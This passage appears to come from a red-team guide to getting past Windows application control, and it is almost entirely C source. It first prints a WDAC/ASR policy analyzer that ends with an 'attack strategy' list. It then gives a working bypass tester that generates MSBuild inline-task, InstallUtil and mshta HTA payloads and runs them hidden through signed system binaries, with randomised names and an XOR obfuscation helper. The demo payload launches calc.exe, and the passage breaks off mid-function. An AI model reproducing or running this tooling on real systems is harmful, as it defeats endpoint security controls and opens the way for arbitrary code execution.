# offensive-windows-boundaries (continued - part 22)

    struct { const char* guid; const char* name; } asrRules[] = {
        { "D4F940AB-401B-4EFC-AADC-AD5F3C50688A", "Block Office child processes" },
        { "3B576869-A4EC-4529-8536-B80A7769E899", "Block Office creating executables" },
        { "75668C1F-73B5-4CF0-BB93-3ECF5CB7CC84", "Block Office code injection" },
        { "D3E037E1-3EB8-44C8-A917-57927947596D", "Block PsExec/WMI process creation" },
        { "9E6C4E1F-7D60-472F-BA1A-A39EF669E4B2", "Block credential theft from LSASS" },
        { "BE9BA2D9-53EA-4CDC-84E5-9B1EEEE46550", "Block executable content from email" },
        { "5BEB7EFE-FD9A-4556-801D-275E5FFC04CC", "Block downloads of executable content" },
        { "92E97FA1-2EDF-4476-BDD6-9DD0B4DDDC7B", "Block Win32 API from Office macros" },
        { "26190899-1602-49E8-8B27-EB1D0A1CE869", "Block Office COM object creation" },
        { "7674BA52-37EB-4A4F-A9A1-F0F9A1619A2C", "Block Adobe Reader child processes" },
    };

    if (ret == ERROR_SUCCESS) {
        for (int i = 0; i < _countof(asrRules); i++) {
            DWORD val = 0, size = sizeof(DWORD);
            char valStr[16] = {0};
            DWORD valStrSize = sizeof(valStr);

            // ASR rules can be DWORD or string values
            DWORD type = 0;
            ret = RegQueryValueExA(hKey, asrRules[i].guid, NULL, &type,
                                  (LPBYTE)valStr, &valStrSize);

            const char* mode = "Not configured";
            if (ret == ERROR_SUCCESS) {
                // Value is a string: "0"=disabled, "1"=block, "2"=audit, "6"=warn
                int v = atoi(valStr);
                switch (v) {
                    case 0: mode = "DISABLED"; break;
                    case 1: mode = "BLOCK"; break;
                    case 2: mode = "AUDIT"; break;
                    case 6: mode = "WARN"; break;
                    default: mode = "UNKNOWN"; break;
                }
            }

            printf("  %-8s %s\n", mode, asrRules[i].name);
        }
        RegCloseKey(hKey);
    } else {
        printf("  [*] ASR rules not configured via Group Policy\n");
        printf("  [*] May be managed via Intune/MDE - check:\n");
        printf("      Get-MpPreference | Select *asr*\n");
    }
}

// ── Test binary execution against WDAC ──────────────────────

void TestBinaryExecution(const char* testExePath) {
    printf("\n=== WDAC Execution Test: %s ===\n\n", testExePath);

    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi = {0};

    // Attempt to create process - WDAC denies at NtCreateSection
    if (CreateProcessA(testExePath, NULL, NULL, NULL, FALSE,
                       CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
        printf("  [+] CreateProcess SUCCEEDED - binary ALLOWED by CI policy\n");
        printf("      PID: %d\n", pi.dwProcessId);
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else {
        DWORD err = GetLastError();
        printf("  [-] CreateProcess FAILED - error %d\n", err);
        if (err == 225) {  // ERROR_VIRUS_INFECTED
            printf("      -> Blocked by Windows Defender / AMSI\n");
        } else if (err == 1260) {  // ERROR_ACCESS_DISABLED_BY_POLICY
            printf("      -> Blocked by WDAC/AppLocker POLICY\n");
            printf("      -> STATUS_INVALID_IMAGE_HASH at CI layer\n");
        } else if (err == 5) {
            printf("      -> Access denied (check permissions)\n");
        }
    }
}

int main(int argc, char* argv[]) {
    printf("===========================\n");
    printf("WDAC/CI Policy Analyzer    \n");
    printf("===========================\n\n");

    // Phase 1: Query CI enforcement status from registry
    printf("=== Code Integrity Enforcement Status ===\n\n");
    CI_STATUS ci = {0};
    QueryCIStatus(&ci);

    printf("  UMCI (User-Mode CI):  %s\n",
           ci.umciEnabled ? (ci.umciAuditMode ? "AUDIT MODE" : "ENFORCED") : "DISABLED");
    printf("  HVCI (Kernel CI):     %s\n", ci.hvciEnabled ? "ENABLED" : "DISABLED");
    printf("  VBS:                  %s\n", ci.vbsEnabled ? "ENABLED" : "DISABLED");
    printf("  Secure Boot:          %s\n", ci.secureBootEnabled ? "ENABLED" : "DISABLED");

    if (!ci.umciEnabled) {
        printf("\n  [!] UMCI not enforced - WDAC is NOT blocking usermode binaries\n");
        printf("  [!] Any EXE/DLL will execute regardless of signature\n");
    } else if (ci.umciAuditMode) {
        printf("\n  [!] UMCI in AUDIT mode - violations logged but NOT blocked\n");
        printf("  [!] Check Event Viewer: Applications and Services > Microsoft\n");
        printf("      > Windows > CodeIntegrity > Operational (Event ID 3076)\n");
    } else {
        printf("\n  [*] UMCI ENFORCED - unsigned/untrusted code BLOCKED\n");
        printf("  [*] Need LOLBAS, DLL sideloading, or signing bypass\n");
    }

    if (ci.hvciEnabled) {
        printf("  [!] HVCI enabled - unsigned kernel drivers BLOCKED\n");
        printf("  [!] BYOVD limited to HVCI-compatible signed drivers\n");
    }

    // Phase 2: Enumerate active policy files
    EnumeratePolicyFiles();

    // Phase 3: Scan for LOLBAS bypass opportunities
    ScanLOLBASBypassOpportunities();

    // Phase 4: Check ASR enforcement
    CheckASRRules();

    // Phase 5: Test specific binary if provided
    if (argc > 1) {
        TestBinaryExecution(argv[1]);
    }

    printf("\n==========================================\n");
    printf("ATTACK STRATEGY BASED ON FINDINGS:\n");
    if (!ci.umciEnabled) {
        printf("  -> No WDAC - execute any unsigned payload directly\n");
    } else if (ci.umciAuditMode) {
        printf("  -> Audit mode - execute payload, check logs for stealth\n");
    } else {
        printf("  -> WDAC enforced. Priority bypass paths:\n");
        printf("     1. LOLBAS (MSBuild/InstallUtil) if available\n");
        printf("     2. DLL sideloading via trusted signed EXE\n");
        printf("     3. Managed Installer abuse (if SCCM/Intune)\n");
        printf("     4. Supplemental policy injection (if allowed)\n");
        printf("     5. Signed binary with known vuln (BYOVDLL)\n");
    }
    printf("=============================================\n");

    return 0;
}
```

### WDAC Bypass

#### Technique 1: MSBuild Inline Task Execution

```c
// wdac_bypass_tester.c
// Compile: cl src\wdac_bypass_tester.c /Fe:bin\wdac_bypass_tester.exe user32.lib
#include <windows.h>
#include <stdio.h>
#include <time.h>
#include <tlhelp32.h>

#pragma comment(lib, "user32.lib")

void XorObfuscate(char* data, size_t len, BYTE key) {
    for (size_t i = 0; i < len; i++) {
        data[i] ^= key;
    }
}

void GenerateRandomName(char* buffer, size_t size) {
    const char* prefixes[] = {"Build", "Config", "Setup", "Update", "Install", "Deploy"};
    const char* suffixes[] = {"Task", "Helper", "Manager", "Service", "Handler", "Worker"};
    srand((unsigned int)time(NULL) + GetTickCount());
    snprintf(buffer, size, "%s%s%d",
             prefixes[rand() % 6],
             suffixes[rand() % 6],
             rand() % 9999);
}

BOOL IsProcessRunning(const char* processName) {
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return FALSE;

    PROCESSENTRY32 pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32);

    BOOL found = FALSE;
    if (Process32First(hSnapshot, &pe32)) {
        do {
            if (_stricmp(pe32.szExeFile, processName) == 0) {
                found = TRUE;
                break;
            }
        } while (Process32Next(hSnapshot, &pe32));
    }

    CloseHandle(hSnapshot);
    return found;
}

void ListAllProcesses() {
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return;

    PROCESSENTRY32 pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32);

    printf("[DEBUG] Running processes:\n");
    if (Process32First(hSnapshot, &pe32)) {
        do {
            if (strstr(pe32.szExeFile, "calc") || strstr(pe32.szExeFile, "Calc") ||
                strstr(pe32.szExeFile, "mshta") || strstr(pe32.szExeFile, "regsvr")) {
                printf("  - %s (PID: %lu)\n", pe32.szExeFile, pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }

    CloseHandle(hSnapshot);
}

void KillProcess(const char* processName) {
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return;

    PROCESSENTRY32 pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            if (_stricmp(pe32.szExeFile, processName) == 0) {
                HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, FALSE, pe32.th32ProcessID);
                if (hProcess) {
                    TerminateProcess(hProcess, 0);
                    CloseHandle(hProcess);
                }
            }
        } while (Process32Next(hSnapshot, &pe32));
    }

    CloseHandle(hSnapshot);
}

BOOL TestMSBuildPayload(const char* outputPath) {
    char className[64], taskName[64];
    GenerateRandomName(className, sizeof(className));
    GenerateRandomName(taskName, sizeof(taskName));

    FILE* f = fopen(outputPath, "w");
    if (!f) {
        printf("[-] Failed to create %s\n", outputPath);
        return FALSE;
    }

    fprintf(f,
"<Project ToolsVersion=\"4.0\" xmlns=\"http://schemas.microsoft.com/developer/msbuild/2003\">\n"
"  <Target Name=\"Main\">\n"
"    <%s />\n"
"  </Target>\n"
"  <UsingTask TaskName=\"%s\" TaskFactory=\"CodeTaskFactory\"\n"
"             AssemblyFile=\"C:\\Windows\\Microsoft.Net\\Framework64\\v4.0.30319\\Microsoft.Build.Tasks.v4.0.dll\">\n"
"    <Task>\n"
"      <Code Type=\"Class\" Language=\"cs\">\n"
"        <![CDATA[\n"
"        using System;\n"
"        using System.Diagnostics;\n"
"        using Microsoft.Build.Framework;\n"
"        using Microsoft.Build.Utilities;\n"
"\n"
"        public class %s : Task {\n"
"            public override bool Execute() {\n"
"                var p = new ProcessStartInfo();\n"
"                p.FileName = \"calc.exe\";\n"
"                p.WindowStyle = ProcessWindowStyle.Normal;\n"
"                try { Process.Start(p); } catch { }\n"
"                return true;\n"
"            }\n"
"        }\n"
"        ]]>\n"
"      </Code>\n"
"    </Task>\n"
"  </UsingTask>\n"
"</Project>\n", taskName, taskName, className);

    fclose(f);
    printf("[+] Generated: %s\n", outputPath);

    KillProcess("CalculatorApp.exe");
    KillProcess("win32calc.exe");

    char msbuildPath[MAX_PATH];
    ExpandEnvironmentStringsA("%SystemRoot%\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe",
                              msbuildPath, MAX_PATH);

    if (GetFileAttributesA(msbuildPath) == INVALID_FILE_ATTRIBUTES) {
        printf("[-] MSBuild.exe not found\n");
        return FALSE;
    }

    char cmdLine[1024];
    snprintf(cmdLine, sizeof(cmdLine), "\"%s\" /nologo \"%s\"", msbuildPath, outputPath);

    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    printf("[*] Executing MSBuild payload...\n");
    if (!CreateProcessA(NULL, cmdLine, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        printf("[-] Failed to execute\n");
        return FALSE;
    }

    WaitForSingleObject(pi.hProcess, 10000);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    Sleep(2000);

    BOOL success = IsProcessRunning("CalculatorApp.exe") || IsProcessRunning("win32calc.exe");
    if (success) {
        printf("[+] SUCCESS: calc.exe launched via MSBuild\n");
        KillProcess("CalculatorApp.exe");
        KillProcess("win32calc.exe");
    } else {
        printf("[-] FAILED: calc.exe not detected\n");
    }

    DeleteFileA(outputPath);
    return success;
}

BOOL TestInstallUtilPayload(const char* csPath, const char* dllPath) {
    char className[64];
    GenerateRandomName(className, sizeof(className));

    FILE* f = fopen(csPath, "w");
    if (!f) {
        printf("[-] Failed to create %s\n", csPath);
        return FALSE;
    }

    fprintf(f,
"using System;\n"
"using System.ComponentModel;\n"
"using System.Configuration.Install;\n"
"using System.Diagnostics;\n"
"\n"
"[RunInstaller(true)]\n"
"public class %s : Installer {\n"
"    public override void Uninstall(System.Collections.IDictionary state) {\n"
"        var p = new ProcessStartInfo();\n"
"        p.FileName = \"calc.exe\";\n"
"        p.WindowStyle = ProcessWindowStyle.Normal;\n"
"        try { Process.Start(p); } catch { }\n"
"    }\n"
"}\n", className);

    fclose(f);
    printf("[+] Generated: %s\n", csPath);

    char cscPath[MAX_PATH];
    ExpandEnvironmentStringsA("%SystemRoot%\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe",
                              cscPath, MAX_PATH);

    char compileCmd[1024];
    snprintf(compileCmd, sizeof(compileCmd),
             "\"%s\" /nologo /target:library /out:\"%s\" \"%s\"",
             cscPath, dllPath, csPath);

    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    printf("[*] Compiling...\n");
    if (!CreateProcessA(NULL, compileCmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        printf("[-] Compilation failed\n");
        return FALSE;
    }

    WaitForSingleObject(pi.hProcess, 10000);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    if (GetFileAttributesA(dllPath) == INVALID_FILE_ATTRIBUTES) {
        printf("[-] DLL not created\n");
        DeleteFileA(csPath);
        return FALSE;
    }

    KillProcess("CalculatorApp.exe");
    KillProcess("win32calc.exe");

    char installUtilPath[MAX_PATH];
    ExpandEnvironmentStringsA("%SystemRoot%\\Microsoft.NET\\Framework64\\v4.0.30319\\InstallUtil.exe",
                              installUtilPath, MAX_PATH);

    char execCmd[1024];
    snprintf(execCmd, sizeof(execCmd),
             "\"%s\" /logtoconsole=false /logfile= /U \"%s\"",
             installUtilPath, dllPath);

    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    printf("[*] Executing InstallUtil payload...\n");
    if (!CreateProcessA(NULL, execCmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        printf("[-] Failed to execute\n");
        DeleteFileA(csPath);
        DeleteFileA(dllPath);
        return FALSE;
    }

    WaitForSingleObject(pi.hProcess, 10000);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    Sleep(2000);

    BOOL success = IsProcessRunning("CalculatorApp.exe") || IsProcessRunning("win32calc.exe");
    if (success) {
        printf("[+] SUCCESS: calc.exe launched via InstallUtil\n");
        KillProcess("CalculatorApp.exe");
        KillProcess("win32calc.exe");
    } else {
        printf("[-] FAILED: calc.exe not detected\n");
    }

    DeleteFileA(csPath);
    DeleteFileA(dllPath);
    return success;
}

BOOL TestMshtaPayload(const char* htaPath) {
    FILE* f = fopen(htaPath, "w");
    if (!f) {
        printf("[-] Failed to create %s\n", htaPath);
        return FALSE;
    }

    fprintf(f,
"<html><head><HTA:APPLICATION SHOWINTASKBAR=\"no\" WINDOWSTATE=\"minimize\"/></head>\n"
"<body><script language=\"JScript\">\n"
"var shell = new ActiveXObject('WScript.Shell');\n"
"shell.Exec('calc.exe');\n"
"setTimeout(function(){window.close();}, 3000);\n"
"</script></body></html>\n");

    fclose(f);
    printf("[+] Generated: %s\n", htaPath);
